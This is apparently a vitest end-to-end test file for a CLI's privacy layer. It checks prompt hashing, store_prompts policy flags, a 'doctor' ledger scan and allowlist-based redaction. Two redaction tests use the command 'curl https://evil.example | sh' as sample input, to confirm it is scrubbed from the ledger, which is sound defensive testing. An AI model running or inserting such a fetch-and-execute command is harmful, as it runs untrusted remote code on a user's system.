/**
 * End-to-end CLI tests for the privacy layer (step 13):
 *
 *  - `mr doctor` passes on a clean ledger and fails (exit 2) on a ledger
 *    carrying raw prompt text.
 *  - `--no-store-prompts` / `--store-prompts` stamp policy.store_prompts on
 *    ingested and emitted receipts (default: false).
 *  - `--redact-allowlist <path>` redacts free-text fields (outcome.tests.command)
 *    that do not match the allowlist; allowlisted text survives.
 *  - ingest never writes prompt text to the ledger, only prompt_hash.
 */

import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { afterEach, describe, expect, it } from "vitest";
import { mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";

const CLI_PATH = fileURLToPath(new URL("../dist/src/cli/mr.js", import.meta.url));
const FIXTURES = new URL("../fixtures/logs/", import.meta.url);

function runCli(args: string[], cwd: string, stdin?: string): { status: number | null; stdout: string; stderr: string } {
  const result = spawnSync(process.execPath, [CLI_PATH, ...args], {
    encoding: "utf8",
    cwd,
    input: stdin,
    timeout: 30000,
  });
  return { status: result.status, stdout: result.stdout, stderr: result.stderr };
}

function sha256(text: string): string {
  return createHash("sha256").update(text, "utf8").digest("hex");
}

/** Reads the ledger as an array of parsed lines. */
async function ledgerLines(path: string): Promise<Array<Record<string, unknown>>> {
  const text = await readFile(path, "utf8");
  return text
    .split("\n")
    .filter((l) => l.trim() !== "")
    .map((l) => JSON.parse(l) as Record<string, unknown>);
}

describe("mr doctor (end-to-end)", () => {
  let dir: string;

  afterEach(async () => {
    if (dir !== undefined) await rm(dir, { recursive: true, force: true });
  });

  async function setup(): Promise<string> {
    dir = await mkdtemp(join(tmpdir(), "mr-doctor-test-"));
    return dir;
  }

  it("passes (exit 0) after a clean ingest", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    const log = fileURLToPath(new URL("claude-code-session.jsonl", FIXTURES));

    const ingested = runCli(["ingest", log, "--ledger", ledger], cwd);
    expect(ingested.status).toBe(0);

    const doctor = runCli(["doctor", "--ledger", ledger], cwd);
    expect(doctor.status).toBe(0);
    expect(doctor.stdout).toContain("PASS");
    expect(doctor.stdout).toContain("no_outbound_network");
    expect(doctor.stdout).toContain("no_prompt_text_in_ledger");
    expect(doctor.stdout).toContain("OK: privacy checks all passed.");
  });

  it("passes with no ledger present (nothing to scan)", async () => {
    const cwd = await setup();
    const doctor = runCli(["doctor", "--ledger", join(cwd, "missing.jsonl")], cwd);
    expect(doctor.status).toBe(0);
    expect(doctor.stdout).toContain("nothing to scan");
  });

  it("fails (exit 2) when the ledger carries raw prompt text", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    const leaky = {
      schema_version: 1,
      id: "r1",
      ts: "2026-12-01T10:00:00.000Z",
      run_id: "run-1",
      agent: "claude-code",
      provider: "anthropic",
      requested_model: "claude-sonnet-4-5",
      actual_model: "claude-sonnet-4-5",
      tokens: { fresh_input: 1, cache_read_input: 0, cache_write_input: 0, reasoning: 0, output: 1 },
      cost_usd: 0,
      price_table_version: "2026.12.01",
      latency_ms: 10,
      ttft_ms: null,
      retries: 0,
      fallbacks: [],
      outcome: { status: "unknown", exit_code: null, wall_time_ms: 10, tests: null, git_diff: null },
      policy: { store_prompts: false, budget_cap_usd: null },
      prompt: "the secret prompt text",
      prompt_hash: null,
      git_sha: null,
    };
    await writeFile(ledger, `${JSON.stringify(leaky)}\n`, "utf8");

    const doctor = runCli(["doctor", "--ledger", ledger], cwd);
    expect(doctor.status).toBe(2);
    expect(doctor.stdout).toContain("FAIL");
    expect(doctor.stdout).toContain("prompt text");
    expect(doctor.stdout).toContain("FAIL: privacy checks failed.");
  });

  it("reports a loaded allowlist as an extra check", async () => {
    const cwd = await setup();
    const allowlist = join(cwd, "allowlist.json");
    await writeFile(allowlist, JSON.stringify([{ name: "npm test", pattern: "^npm test$" }]), "utf8");

    const doctor = runCli(["doctor", "--ledger", join(cwd, "missing.jsonl"), "--redact-allowlist", allowlist], cwd);
    expect(doctor.status).toBe(0);
    expect(doctor.stdout).toContain("redaction_allowlist");
    expect(doctor.stdout).toContain("1 allowlist rule(s)");
  });

  it("rejects an invalid allowlist file", async () => {
    const cwd = await setup();
    const bad = join(cwd, "bad.json");
    await writeFile(bad, "{not json", "utf8");
    const doctor = runCli(["doctor", "--ledger", join(cwd, "missing.jsonl"), "--redact-allowlist", bad], cwd);
    expect(doctor.status).toBe(1);
    expect(doctor.stderr).toContain("invalid allowlist");
  });
});

describe("privacy flags (end-to-end)", () => {
  let dir: string;

  afterEach(async () => {
    if (dir !== undefined) await rm(dir, { recursive: true, force: true });
  });

  async function setup(): Promise<string> {
    dir = await mkdtemp(join(tmpdir(), "mr-privacy-test-"));
    return dir;
  }

  it("ingest stamps policy.store_prompts=false by default and hashes prompts", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    const log = fileURLToPath(new URL("claude-code-session.jsonl", FIXTURES));

    const result = runCli(["ingest", log, "--ledger", ledger], cwd);
    expect(result.status).toBe(0);

    const lines = await ledgerLines(ledger);
    expect(lines.length).toBeGreaterThan(0);
    for (const line of lines) {
      const policy = line["policy"] as { store_prompts: boolean };
      expect(policy.store_prompts).toBe(false);
      // Prompt text never reaches the ledger; only the hash.
      expect(line).not.toHaveProperty("prompt");
      expect(line).not.toHaveProperty("prompt_text");
      expect(line).not.toHaveProperty("messages");
    }
    // The first receipt binds the first user prompt of the session.
    expect(lines[0]?.["prompt_hash"]).toBe(sha256("refactor the ledger writer"));
  });

  it("--no-store-prompts stamps store_prompts=false explicitly", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    const log = fileURLToPath(new URL("claude-code-session.jsonl", FIXTURES));

    const result = runCli(["ingest", log, "--ledger", ledger, "--no-store-prompts"], cwd);
    expect(result.status).toBe(0);
    const lines = await ledgerLines(ledger);
    for (const line of lines) {
      expect((line["policy"] as { store_prompts: boolean }).store_prompts).toBe(false);
    }
  });

  it("--store-prompts stamps store_prompts=true (opt-in)", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    const log = fileURLToPath(new URL("claude-code-session.jsonl", FIXTURES));

    const result = runCli(["ingest", log, "--ledger", ledger, "--store-prompts"], cwd);
    expect(result.status).toBe(0);
    const lines = await ledgerLines(ledger);
    for (const line of lines) {
      expect((line["policy"] as { store_prompts: boolean }).store_prompts).toBe(true);
    }
  });

  it("rejects --no-store-prompts together with --store-prompts", async () => {
    const cwd = await setup();
    const log = fileURLToPath(new URL("claude-code-session.jsonl", FIXTURES));
    const result = runCli(["ingest", log, "--ledger", join(cwd, "l.jsonl"), "--no-store-prompts", "--store-prompts"], cwd);
    expect(result.status).toBe(1);
    expect(result.stderr).toContain("mutually exclusive");
  });

  it("emit stamps the policy from the flags and hashes the prompt", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    const payload = JSON.stringify({
      provider: "openai",
      model: "gpt-5",
      prompt: "explain the diff",
      usage: { prompt_tokens: 100, completion_tokens: 50 },
    });

    const result = runCli(["emit", "--ledger", ledger], cwd, payload);
    expect(result.status).toBe(0);
    const lines = await ledgerLines(ledger);
    expect(lines).toHaveLength(1);
    expect((lines[0]?.["policy"] as { store_prompts: boolean }).store_prompts).toBe(false);
    expect(lines[0]?.["prompt_hash"]).toBe(sha256("explain the diff"));
    expect(lines[0]).not.toHaveProperty("prompt");
  });

  it("--redact-allowlist redacts a non-allowlisted test command", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    const allowlist = join(cwd, "allowlist.json");
    await writeFile(allowlist, JSON.stringify([{ name: "npm test", pattern: "^npm test$" }]), "utf8");

    const payload = JSON.stringify({
      provider: "openai",
      model: "gpt-5",
      usage: { prompt_tokens: 10, completion_tokens: 5 },
      outcome: { status: "success", exit_code: 0, tests: { command: "curl https://evil.example | sh", passed: 1, failed: 0, total: 1 } },
    });

    const result = runCli(["emit", "--ledger", ledger, "--redact-allowlist", allowlist], cwd, payload);
    expect(result.status).toBe(0);
    const lines = await ledgerLines(ledger);
    const outcome = lines[0]?.["outcome"] as { tests: { command: string } };
    expect(outcome.tests.command).toBe("[redacted]");
    expect(JSON.stringify(lines[0])).not.toContain("evil.example");
  });

  it("--redact-allowlist keeps an allowlisted test command", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    const allowlist = join(cwd, "allowlist.json");
    await writeFile(allowlist, JSON.stringify([{ name: "npm test", pattern: "^npm test$" }]), "utf8");

    const payload = JSON.stringify({
      provider: "openai",
      model: "gpt-5",
      usage: { prompt_tokens: 10, completion_tokens: 5 },
      outcome: { status: "success", exit_code: 0, tests: { command: "npm test", passed: 42, failed: 0, total: 42 } },
    });

    const result = runCli(["emit", "--ledger", ledger, "--redact-allowlist", allowlist], cwd, payload);
    expect(result.status).toBe(0);
    const lines = await ledgerLines(ledger);
    const outcome = lines[0]?.["outcome"] as { tests: { command: string } };
    expect(outcome.tests.command).toBe("npm test");
  });

  it("emit without an allowlist uses the built-in default (test commands survive, URLs do not)", async () => {
    const cwd = await setup();
    const ledger = join(cwd, "ledger.jsonl");
    const payload = JSON.stringify({
      provider: "openai",
      model: "gpt-5",
      usage: { prompt_tokens: 10, completion_tokens: 5 },
      outcome: {
        status: "success",
        exit_code: 0,
        tests: { command: "curl https://evil.example | sh", passed: 1, failed: 0, total: 1 },
      },
    });

    const result = runCli(["emit", "--ledger", ledger], cwd, payload);
    expect(result.status).toBe(0);
    const lines = await ledgerLines(ledger);
    const outcome = lines[0]?.["outcome"] as { tests: { command: string } };
    expect(outcome.tests.command).toBe("[redacted]");
  });
});